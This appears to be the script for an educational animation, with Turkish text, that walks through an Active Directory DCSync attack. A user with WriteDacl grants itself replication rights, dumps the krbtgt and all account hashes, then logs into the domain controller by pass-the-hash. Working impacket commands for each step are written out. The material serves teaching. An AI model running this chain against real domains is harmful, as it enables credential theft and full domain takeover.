/* DCSync akış animasyonu (motor: anim-core.js) */
KAnim((h) => {
  "use strict";
  const { $, op, pos, fade, alongPath, flyTo, pop, ring, pill, keyShape, renderZoom, reveal, wait, later, drawArc } = h;

  const Z = [
    {
      title: "Durum",
      hl: [[1]],
      rows: [
        [["elde              ", "t-m"], "jdoe (parola: Winter2025!)"],
        [["jdoe → corp.local ", "t-m"], ["WriteDacl", "t-a"]],
        [["DC02 → DC01       ", "t-m"], "DRSUAPI ile replikasyon"],
        [],
        [["hedef             ", "t-m"], "domain'deki tüm hash'ler"],
      ],
    },
    {
      title: "LDAP · DC01:389",
      hl: [[1]],
      rows: [
        [["modify  ", "t-bold"], "DC=corp,DC=local"],
        [["  nTSecurityDescriptor", "t-a"]],
        ["    += jdoe: DS-Replication-Get-Changes"],
        ["    += jdoe: DS-Replication-Get-Changes-All"],
        [],
        [["izin    ", "t-m"], "jdoe'nin WriteDacl yetkisi ", ["✓", "t-ok"]],
      ],
    },
    {
      title: "DRSUAPI · DC01",
      hl: [[3]],
      rows: [
        [["DsBind         ", "t-bold"], "jdoe olarak"],
        [["DsGetNCChanges ", "t-bold"], "CN=krbtgt,CN=Users,DC=corp,DC=local"],
        [],
        [["DC01  ", "t-m"], "jdoe'de replikasyon yetkisi var mı? ", ["✓", "t-ok"]],
        [["krbtgt         ", "t-bold"], ["NT 7c1e9f04b2a85d3e6f19c0a7d4b3e821", "t-b"]],
      ],
    },
    {
      title: "DRSUAPI · DC01",
      hl: [[1]],
      rows: [
        [["DsGetNCChanges ", "t-bold"], "domain'deki tüm hesaplar"],
        [["Administrator  ", "t-m"], ["b4d9c2e17a3f8065d1e9a4c7f02b6e38", "t-a"]],
        [["DC01$          ", "t-m"], "3c9e1b7f0a2d48e6c5f19b3a7d2e40c8"],
        [["svc_sql        ", "t-m"], "72f0eefcc213ea8f350773b831cf2c9c"],
        [["jdoe           ", "t-m"], "…"],
      ],
    },
    {
      title: "Sonuç",
      hl: [[3, "ok"]],
      rows: [
        [["$ ", "t-m"], "impacket-psexec -hashes :b4d9c2e1… Administrator@dc01"],
        [["C:\\> ", "t-m"], "whoami"],
        [],
        [["nt authority\\system", "t-ok t-bold"]],
        [],
        [["Hash'ler DC01'de kod çalıştırılmadan alındı.", "t-m"]],
      ],
    },
  ];

  const DC = { x: 600, y: 196 };
  const DC2 = { x: 850, y: 196 };
  const ATTR = { x: 600, y: 296 };
  const RES_START = { x: 556, y: 214 };
  const RES_END = { x: 200, y: 214 };
  const SLOT = [{ x: 112, y: 408 }, { x: 240, y: 408 }, { x: 368, y: 408 }];

  const L = { req: $("lane-req"), res: $("lane-res"), req3: $("lane3-req"), res3: $("lane3-res") };
  const S = {
    att: $("n-att"), dc: $("n-dc"), dc2: $("n-dc2"), lanes: $("lanes"), lanes3: $("lanes3"),
    laneLabel: $("lane-label"), lane3Label: $("lane3-label"),
    loot: [$("loot-krb"), $("loot-adm"), $("loot-dc")], attr: $("dc-attr"),
    arcG: $("arc-g"), arc: $("arc"), arcLabel: $("arc-label"), dcOk: $("dc-ok"),
  };
  const setLane = (t) => { S.laneLabel.textContent = t; };
  const LOGIN = "Administrator olarak DC01'e giriş";

  function reset() {
    [S.att, S.dc, S.dc2, S.lanes, S.lanes3, ...S.loot, S.attr, S.arcG, S.dcOk].forEach((n) => op(n, 0));
    S.dcOk.style.transform = "";
    S.arcLabel.textContent = "";
    S.lane3Label.textContent = "";
    op(S.arcLabel, 1);
    setLane("");
  }

  function send(label) {
    const p = pill(label);
    return alongPath(p, L.req, 1000).then(() => { p.remove(); ring(DC); });
  }

  async function back(cls, slot) {
    const k = keyShape(cls);
    pos(k, RES_START.x, RES_START.y);
    op(k, 0);
    await fade(k, 1, 200);
    await alongPath(k, L.res, 1100);
    await flyTo(k, RES_END, SLOT[slot], 700, { s0: 1, s1: 2, lift: 30 });
    k.remove();
    op(S.loot[slot], 1);
  }

  /* DC02 ile DC01 arasındaki normal replikasyon */
  async function replicate() {
    const p = pill("GetNCChanges");
    await alongPath(p, L.req3, 900, 0.8);
    p.remove();
    ring(DC);
    await wait(200);
    const k = keyShape("c-acc");
    await alongPath(k, L.res3, 900);
    k.remove();
    ring(DC2);
  }

  const steps = [
    {
      short: "Başlangıç",
      title: "Başlangıç: DC'ler arası replikasyon",
      body: "DC02, DC01'den değişiklikleri DRSUAPI ile ister ve hash'ler dahil tüm attribute'ları alır. DC01 yalnızca isteyen hesabın {{replrights|replikasyon yetkisine}} bakar. jdoe'nin domain object'i üzerinde {{writedacl|WriteDacl}} yetkisi var.",
      final() {
        op(S.att, 1); op(S.dc, 1); op(S.dc2, 1); op(S.lanes, 1); op(S.lanes3, 1);
        S.lane3Label.textContent = "DRSUAPI";
        renderZoom(Z[0]);
      },
      async play() {
        const r = renderZoom(Z[0], true);
        await Promise.all([
          fade(S.att, 1, 500),
          later(150, () => fade(S.dc, 1, 500)),
          later(300, () => fade(S.dc2, 1, 500)),
          later(450, () => fade(S.lanes, 1, 600)),
          later(600, () => fade(S.lanes3, 1, 600)),
        ]);
        S.lane3Label.textContent = "DRSUAPI";
        reveal(r, 140);
        fade(r.hl[1], 1, 300);
        await replicate();
      },
    },
    {
      short: "Yetki ekle",
      title: "jdoe kendine replikasyon yetkisi verir",
      body: "WriteDacl, domain object'inin ACL'ini değiştirmeye izin verir. jdoe LDAP ile kendine DS-Replication-Get-Changes ve DS-Replication-Get-Changes-All yetkilerini ekler. Hesap zaten bu yetkilere sahipse bu adım atlanır.",
      tech: "impacket-dacledit -action write -rights DCSync -target-dn 'DC=corp,DC=local' -principal jdoe -dc-ip 10.0.0.10 corp.local/jdoe:'Winter2025!'",
      final() {
        setLane("LDAP · 389");
        op(S.attr, 1);
        renderZoom(Z[1]);
      },
      async play() {
        setLane("LDAP · 389");
        const r = renderZoom(Z[1], true);
        reveal(r.slice(0, 4), 200);
        await send("LDAP · modify ACL");
        await wait(250);
        op(S.attr, 0);
        await fade(S.attr, 1, 500);
        fade(r.hl[1], 1, 300);
        await reveal(r.slice(4), 220);
      },
    },
    {
      short: "DCSync",
      title: "DCSync: krbtgt hash'i",
      body: "Saldırgan DC01'e bir DC gibi bağlanır ve krbtgt hesabının replikasyonunu ister. DC01 jdoe'nin yetkisini görür ve hash'i gönderir. Bu hash'le <a href=\"../golden-ticket/index.html\">Golden Ticket</a> üretilebilir.",
      tech: "impacket-secretsdump -just-dc-user krbtgt corp.local/jdoe:'Winter2025!'@dc01.corp.local",
      final() {
        setLane("DRSUAPI · RPC");
        op(S.loot[0], 1);
        renderZoom(Z[2]);
      },
      async play() {
        setLane("DRSUAPI · RPC");
        const r = renderZoom(Z[2], true);
        reveal(r.slice(0, 2), 180);
        await send("GetNCChanges · krbtgt");
        await wait(300);
        fade(r.hl[3], 1, 300);
        reveal(r.slice(2), 220);
        await back("c-krb", 0);
      },
    },
    {
      short: "Tüm hash'ler",
      title: "Domain'deki tüm hash'ler",
      body: "Aynı istek bütün domain için yapılır ve her hesabın NT hash'i alınır. Hash'ler Pass-the-Hash ile doğrudan kullanılır ya da hashcat ve John ile kırılır.",
      tech: "impacket-secretsdump -just-dc-ntlm -outputfile corp corp.local/jdoe:'Winter2025!'@dc01.corp.local",
      final() {
        setLane("DRSUAPI · RPC");
        op(S.loot[1], 1); op(S.loot[2], 1);
        renderZoom(Z[3]);
      },
      async play() {
        setLane("DRSUAPI · RPC");
        const r = renderZoom(Z[3], true);
        reveal(r.slice(0, 1), 180);
        await send("GetNCChanges · tümü");
        await wait(300);
        reveal(r.slice(1), 200);
        fade(r.hl[1], 1, 300);
        await back("c-acc", 1);
        await back("c-acc", 2);
      },
    },
    {
      short: "Sonuç",
      title: "Sonuç",
      body: "Administrator hash'iyle DC01'e bağlanılır. Domain tamamen ele geçirilmiştir. İş bitince jdoe'ye eklenen yetkiler geri alınır.",
      tech: "impacket-psexec -hashes :b4d9c2e17a3f8065d1e9a4c7f02b6e38 corp.local/Administrator@dc01.corp.local",
      final() {
        setLane("");
        op(S.lanes, 0); op(S.lanes3, 0);
        op(S.arcG, 1); op(S.dcOk, 1);
        S.arcLabel.textContent = LOGIN;
        renderZoom(Z[4]);
      },
      async play() {
        setLane("");
        const r = renderZoom(Z[4], true);
        fade(S.lanes, 0, 400);
        fade(S.lanes3, 0, 400);
        op(S.arcG, 1);
        S.arcLabel.textContent = LOGIN;
        op(S.arcLabel, 0);
        fade(S.arcLabel, 1, 500);
        const k = keyShape("c-acc");
        await drawArc(S.arc, k);
        k.remove();
        ring(DC, "ok");
        await pop(S.dcOk);
        fade(r.hl[3], 1, 300);
        await reveal(r, 140);
      },
    },
  ];

  return { reset, steps };
});
